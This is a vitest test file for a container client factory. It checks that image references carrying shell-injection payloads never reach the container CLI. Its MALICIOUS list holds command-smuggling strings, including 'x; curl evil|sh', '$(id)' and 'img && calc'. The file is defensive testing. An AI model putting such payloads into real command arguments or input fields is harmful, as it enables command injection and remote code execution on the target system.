import { describe, it, expect, vi, beforeEach } from 'vitest'

// Image references reach container CLI commands run through a shell (exec on
// every platform, spawn on Windows); an invalid one must start no process.

// ============================================================================
// Mocks — must be set up before importing the module under test
// ============================================================================

const mockStopLimaVm = vi.fn()
const mockEnsureLimaReady = vi.fn()
const mockReconcileLimaState = vi.fn().mockResolvedValue(false)

vi.mock('./lima-container-client', () => ({
  LimaContainerClient: {
    isEligible: vi.fn(() => true),
    isAvailable: vi.fn(() => Promise.resolve(true)),
    reconcileRuntimeState: (...args: unknown[]) => mockReconcileLimaState(...args),
    isRunning: vi.fn(() => Promise.resolve(true)),
  },
  getNerdctlWrapperPath: vi.fn(() => '/mock/nerdctl'),
  ensureLimaReady: (...args: unknown[]) => mockEnsureLimaReady(...args),
  stopLimaVm: (...args: unknown[]) => mockStopLimaVm(...args),
}))

vi.mock('./docker-container-client', () => ({
  DockerContainerClient: {
    isEligible: vi.fn(() => true),
    isAvailable: vi.fn(() => Promise.resolve(true)),
    isRunning: vi.fn(() => Promise.resolve(true)),
  },
}))

vi.mock('./podman-container-client', () => ({
  PodmanContainerClient: {
    isEligible: vi.fn(() => true),
    isAvailable: vi.fn(() => Promise.resolve(true)),
    isRunning: vi.fn(() => Promise.resolve(true)),
  },
}))

const mockEnsureAppleContainerReady = vi.fn()

vi.mock('./apple-container-client', () => ({
  AppleContainerClient: {
    // Eligible at module load so apple is in SUPPORTED_RUNNERS for availability tests.
    isEligible: vi.fn(() => true),
    isAvailable: vi.fn(() => Promise.resolve(false)),
    isRunning: vi.fn(() => Promise.resolve(false)),
  },
  ensureAppleContainerReady: (...args: unknown[]) => mockEnsureAppleContainerReady(...args),
}))

const mockStopWSL2Distro = vi.fn()
const mockEnsureWSL2Ready = vi.fn()
const mockKillWSL2PullProcesses = vi.fn()

vi.mock('./wsl2-container-client', () => ({
  WSL2ContainerClient: {
    isEligible: vi.fn(() => false),
    isAvailable: vi.fn(() => Promise.resolve(false)),
    isRunning: vi.fn(() => Promise.resolve(false)),
  },
  getWSL2NerdctlWrapperPath: vi.fn(() => 'C:\\mock\\wsl-nerdctl.cmd'),
  ensureWSL2Ready: (...args: unknown[]) => mockEnsureWSL2Ready(...args),
  stopWSL2Distro: (...args: unknown[]) => mockStopWSL2Distro(...args),
  killWSL2PullProcesses: (...args: unknown[]) => mockKillWSL2PullProcesses(...args),
}))

vi.mock('./mock-container-client', () => ({
  MockContainerClient: vi.fn(),
}))

vi.mock('./platform-k8s-runtime', () => ({
  PlatformK8sRuntimeClient: class {
    static isEligible() { return false }
    static async isAvailable() { return false }
    static async isRunning() { return false }
  },
}))

vi.mock('./lambda-microvm-runtime', () => ({
  LambdaMicroVmRuntimeClient: class {
    static isEligible() { return false }
    static async isAvailable() { return false }
    static async isRunning() { return false }
  },
}))

vi.mock('./cloudflare-container-runtime', () => ({
  CloudflareContainerRuntimeClient: class {
    static isEligible() { return false }
    static async isAvailable() { return false }
    static async isRunning() { return false }
  },
}))

const mockExecWithPath = vi.fn()
const mockSpawnWithPath = vi.fn()
vi.mock('./base-container-client', () => ({
  execWithPath: (...args: unknown[]) => mockExecWithPath(...args),
  spawnWithPath: (...args: unknown[]) => mockSpawnWithPath(...args),
  AGENT_CONTAINER_PATH: '/mock/agent-container',
}))

const mockCreateReadStream = vi.fn()
vi.mock('fs', () => ({
  default: { existsSync: vi.fn(() => false), createReadStream: (...args: unknown[]) => mockCreateReadStream(...args) },
  existsSync: vi.fn(() => false),
  createReadStream: (...args: unknown[]) => mockCreateReadStream(...args),
}))

const mockFindBundledAgentImage = vi.fn((_image: string): unknown => null)
vi.mock('./bundled-agent-image', () => ({
  findBundledAgentImage: (image: string) => mockFindBundledAgentImage(image),
}))

const mockGetSettings = vi.fn()
vi.mock('@shared/lib/config/settings', () => ({
  getSettings: (...args: unknown[]) => mockGetSettings(...args),
}))

vi.mock('os', () => ({
  platform: vi.fn(() => 'darwin'),
}))

const serverFacts = vi.hoisted(() => ({ distribution: 'direct' as 'direct' | 'mac-app-store' }))
vi.mock('@shared/lib/facts/server-facts', () => ({
  getServerFacts: () => ({ os: 'darwin', distribution: serverFacts.distribution }),
}))

const mockCaptureException = vi.fn()
const mockCaptureMessage = vi.fn()
vi.mock('@shared/lib/error-reporting', () => ({
  captureException: (...args: unknown[]) => mockCaptureException(...args),
  captureMessage: (...args: unknown[]) => mockCaptureMessage(...args),
  addErrorBreadcrumb: vi.fn(),
}))

// ============================================================================
// Import module under test — AFTER mocks
// ============================================================================

import { buildImage, checkImageExists, checkImageIntegrity, pullImage } from './client-factory'

// ============================================================================
// Image references reach shell commands (exec everywhere, spawn with a shell on
// Windows): an invalid one is refused before any process is started.
// ============================================================================

describe('invalid image references never reach the container CLI', () => {
  const MALICIOUS = ['x; curl evil|sh', '$(id)', 'a`b`', 'img && calc', 'img --privileged']

  beforeEach(() => {
    vi.clearAllMocks()
  })

  it.each(MALICIOUS)('checkImageExists(%j) reports missing without running a command', async (image) => {
    await expect(checkImageExists('docker', image)).resolves.toBe(false)
    expect(mockExecWithPath).not.toHaveBeenCalled()
  })

  it.each(MALICIOUS)('pullImage(%j) rejects without spawning', async (image) => {
    await expect(pullImage('wsl2', image)).rejects.toThrow(/invalid container image reference/)
    expect(mockSpawnWithPath).not.toHaveBeenCalled()
  })

  it.each(MALICIOUS)('buildImage(%j) rejects without spawning', async (image) => {
    await expect(buildImage('docker', image)).rejects.toThrow(/invalid container image reference/)
    expect(mockSpawnWithPath).not.toHaveBeenCalled()
  })

  it.each(MALICIOUS)('checkImageIntegrity(%j) is inconclusive without spawning', async (image) => {
    const result = await checkImageIntegrity('docker', image)
    expect(result.verdict).toBe('inconclusive')
    expect(mockSpawnWithPath).not.toHaveBeenCalled()
  })

  it('still runs commands for a valid reference', async () => {
    mockExecWithPath.mockResolvedValue({ stdout: '', stderr: '' })
    await expect(checkImageExists('docker', 'localhost:5000/team/agent:v1')).resolves.toBe(true)
    expect(mockExecWithPath).toHaveBeenCalledWith('docker image inspect localhost:5000/team/agent:v1', undefined)
  })
})
